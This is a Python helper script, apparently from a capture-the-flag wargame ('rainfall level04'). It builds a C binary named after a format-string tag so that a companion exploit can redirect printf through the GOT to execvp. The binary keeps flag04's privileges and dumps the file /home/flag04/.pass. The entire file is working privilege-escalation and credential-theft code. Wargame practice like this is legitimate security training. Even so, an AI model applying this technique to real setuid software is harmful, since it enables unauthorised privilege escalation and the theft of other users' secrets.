#!/usr/bin/env python3
"""
rainfall level04 - helper builder for the execvp exploit.

exploit.py overwrites printf's GOT with execvp, so that flush_log's
printf(tag) becomes execvp(tag, argv). `tag` is our format string AND the
program name execvp looks up on PATH. This script compiles a tiny ELF whose
*filename is exactly that tag string* and places it in /home/level04 (which the
launcher puts on PATH). When execvp runs it, euid=flag04 is preserved, so the
helper can read /home/flag04/.pass directly.

The helper does NOT use system()/sh (that would re-drop euid via dash). It reads
the file with raw syscalls and writes it to stdout.
"""
import os
import subprocess
import sys

# Import the exact tag string the exploit uses, so the filename matches 1:1.
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from exploit import TAG  # noqa: E402

HELPER_DIR  = "/home/level04"
FLAG_PATH   = "/home/flag04/.pass"
helper_name = TAG.decode("latin-1")               # the format string as a filename
helper_path = os.path.join(HELPER_DIR, helper_name)

# Minimal C: open + read + write the flag. euid=flag04 is kept across execve,
# so open() succeeds. No shell, no system(), no privilege drop.
HELPER_C = r'''
#include <fcntl.h>
#include <unistd.h>
int main(void) {
    char buf[256];
    int fd = open("%(flag)s", O_RDONLY);   /* euid=flag04 -> allowed */
    if (fd < 0) { const char *e = "open failed\n"; write(2, e, 12); return 1; }
    ssize_t n;
    while ((n = read(fd, buf, sizeof buf)) > 0)
        write(1, buf, n);                  /* dump flag to stdout */
    close(fd);
    return 0;
}
''' % {"flag": FLAG_PATH}

src_path = "/tmp/riviera_helper.c"
with open(src_path, "w") as f:
    f.write(HELPER_C)

# Compile directly to the format-string filename inside /home/level04.
subprocess.run(["gcc", "-O2", "-o", helper_path, src_path], check=True)
os.chmod(helper_path, 0o755)

print(f"[+] helper compiled -> {helper_path!r}")
print(f"[+] PATH must include {HELPER_DIR} when running ./riviera")
